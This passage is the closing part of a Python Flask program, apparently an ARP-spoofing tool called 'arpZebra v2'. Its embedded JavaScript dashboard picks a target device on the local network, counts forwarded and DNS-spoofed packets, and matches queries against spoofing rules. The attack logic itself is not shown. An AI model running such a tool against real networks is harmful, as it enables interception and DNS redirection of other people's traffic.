    const isMe=d.ip===($('myIp').textContent);
    const isGw=d.ip===($('gwIp').textContent);
    tr.className='dev'+(isMe||isGw?' me':'')+(d.ip===target?' sel':'');
    const srcTag={watch:'w',scan:'s',probe:'p'}[d.source]||'';
    tr.innerHTML=`<td>${d.ip}</td><td class="mono">${d.mac}</td>
      <td>${d.hits}</td><td><span class="tag ${srcTag}">${d.source}</span>${isGw?'<span class="tag gw">网关</span>':''}${isMe?'<span class="tag me">本机</span>':''}</td>`;
    if(!isMe&&!isGw){
      tr.onclick=()=>{ selected=d.ip; lastDev=''; renderDevices(devs,target); };
    }
    tb.appendChild(tr);
  });
}

async function poll(){
  try{
    const d=await api('/api/stats');
    if(!d.ok) return;
    // ★ 先更新监听状态（最高优先级，避免被后面代码异常打断）
    const ws=$('watchState');
    if(d.watching){
      ws.innerHTML='<span class="dot on"></span><span style="color:#22c55e">监听中</span>';
      $('watchBtn').textContent='■ 停止监听';
    } else {
      ws.innerHTML='<span class="dot off"></span>未监听';
      $('watchBtn').textContent='▶ 开始监听';
    }
    $('vElapsed').textContent=hms(d.elapsed);
    $('vRx').textContent=d.rx;
    $('vFwd').textContent=d.fwd;
    $('vDns').textContent=d.dns_spoofed;
    $('vTarget').textContent=d.target||'-';
    $('vTmac').textContent=d.target_mac||'-';
    $('gwMac').textContent=d.gateway_mac||'-';
    $('vBytes').textContent=kb(d.bytes_out)+' / '+kb(d.bytes_in);
    $('errBox').textContent=d.err||'';

    try{ drawFlow(d.flow||[]); }catch(e){}
    try{ renderDevices(d.devices||[],d.target); }catch(e){ console.error('renderDevices',e); }

    if(d.running) $('stopBtn').disabled=false;
    else { $('stopBtn').disabled=true; $('startBtn').disabled=false; }

    $('dnsCount').textContent=(d.dns_rules||[]).length+' 条规则';

    try{
      const box=$('dnsBox');
      if(d.dns_log&&d.dns_log.length){
        box.innerHTML=d.dns_log.slice(0,20).map(x=>{
          let hit=false;
          try{ hit=(d.dns_rules||[]).some(r=>new RegExp(r.pattern).test(x.q)); }catch(e){}
          return `<div><span class="mono">${x.t}</span>
            <span class="${hit?'hit':'pass'}">${hit?'✓ ':''}${x.q}</span></div>`;
        }).join('');
      }
    }catch(e){}
  }catch(e){ console.error('poll',e); }
}

loadIfaces();
setInterval(poll,1000);
</script>
</body>
</html>
"""

if __name__ == "__main__":
    if not is_admin():
        print("[!] 需要管理员权限：右键 PowerShell → 以管理员身份运行")
        input("按回车退出...")
        sys.exit(1)
    print("=" * 56)
    print("  arpZebra v2")
    print("  浏览器打开: http://127.0.0.1:5002")
    print("  Ctrl+C 停止")
    print("=" * 56)
    try:
        app.run(host="127.0.0.1", port=5002, threaded=True, debug=False)
    except KeyboardInterrupt:
        S["running"] = False
        S["_stop_watch"] = True
        restore_arp()
        print("\n已停止")
